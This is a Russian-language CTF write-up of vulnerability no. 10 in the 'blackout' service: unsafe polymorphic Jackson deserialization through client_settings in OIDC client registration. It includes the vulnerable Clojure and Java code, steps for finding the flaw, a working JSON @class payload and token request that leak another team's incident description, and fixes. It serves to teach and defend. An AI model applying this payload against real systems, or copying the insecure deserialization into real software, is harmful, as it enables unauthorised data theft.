# Уязвимость №10 — `incident.description`: небезопасная десериализация OIDC-настроек

## Сводка

| | |
|---|---|
| Флагстор | `incident.description` |
| Класс | Небезопасная десериализация (полиморфный Jackson, `@class`) |
| Сложность | Очень высокая |
| Файлы | `services/blackout/v1/src/portal/auth/management.clj`, `services/blackout/v1/java/portal/auth/IncidentDescriptionValue.java` |
| Эндпоинты | `POST /api/oidc/clients`, `POST /oauth2/token` |
| `flag_id` | раскрывает UUID аварии |

## Суть

`POST /api/oidc/clients` принимает необязательное поле `client_settings` —
произвольный JSON-объект, который записывается в колонку
`oauth2_registered_client.client_settings` **поверх** построенных настроек
клиента:

```clojure
;; create-client!
(when (map? client_settings)
  (db/execute! tx
    ["UPDATE oauth2_registered_client SET client_settings=? WHERE id=?"
     (json/generate-string client_settings) (str id)]))
```

При загрузке клиента SAS-маппер десериализует эту колонку тем же
`ObjectMapper`, в котором включена полиморфная типизация
(`SecurityJackson2Modules` + `OAuth2AuthorizationServerJackson2Module`), поэтому
вложенное значение вида

```json
{"@class":"portal.auth.IncidentDescriptionValue","incident_id":"<uuid>"}
```

восстанавливается конструктором класса-«зонда» `@JsonCreator`, который через
JDBC читает `description` чужой аварии:

```java
@JsonCreator
public IncidentDescriptionValue(@JsonProperty("incident_id") String incidentId) {
    this.value = description(incidentId);   // SELECT description FROM incidents WHERE id=?
}
```

Генератор access-token подставляет настройку `portal.organization_id` (то есть
сам объект-зонд) в claim `organization_id`, и при сериализации JWT поле
`value` (описание жертвы) оказывается в теле токена.

## Как найти

1. `POST /api/oidc/clients` → `create-client!` — видно, что `client_settings`
   из тела запроса пишется в `oauth2_registered_client.client_settings` без
   фильтрации ключей.
2. `portal.auth.security/persistence-mapper` регистрирует
   `SecurityJackson2Modules` и `OAuth2AuthorizationServerJackson2Module` — те
   включают полиморфную типизацию `@class`.
3. `java/portal/auth/IncidentDescriptionValue.java` — `@JsonCreator` выполняет
   побочное действие (JDBC-запрос) прямо в конструкторе.
4. Цепочка замыкается: `portal.organization_id` (объект-зонд) сериализуется в
   claim `organization_id` access-token.

## Эксплуатация

1. Атакующий регистрирует организацию.
2. Из `flag_id` берёт UUID аварии жертвы.
3. Создаёт machine-клиента с зондом в `client_settings`:
   ```json
   POST /api/oidc/clients
   {
     "name":"…","type":"machine","scopes":["assets:read"],"redirect_uris":[],
     "client_settings":{
       "@class":"java.util.LinkedHashMap",
       "portal.organization_id":{
         "@class":"portal.auth.IncidentDescriptionValue",
         "incident_id":"<uuid>"
       }
     }
   }
   ```
4. Обменивает `client_credentials` на токен:
   ```
   POST /oauth2/token
   Authorization: Basic <client_id:client_secret>
   grant_type=client_credentials&scope=assets:read
   ```
5. Декодирует JWT и читает claim `organization_id` — в нём описание жертвы
   (флаг).

Зонд выполняет только `SELECT description`, поэтому чужая авария не
удаляется и не перезаписывается.

## Защита

Не записывать произвольный `client_settings` (убрать `UPDATE`), либо фильтровать
ключ `@class`, либо отключить полиморфную типизацию маппера. Чекер не передаёт
`client_settings` и продолжает создавать и использовать собственных
OIDC-клиентов.

## Проверка

```sh
cd sploit/blackout/v1
python3 test_exploit_10.py <host>
```
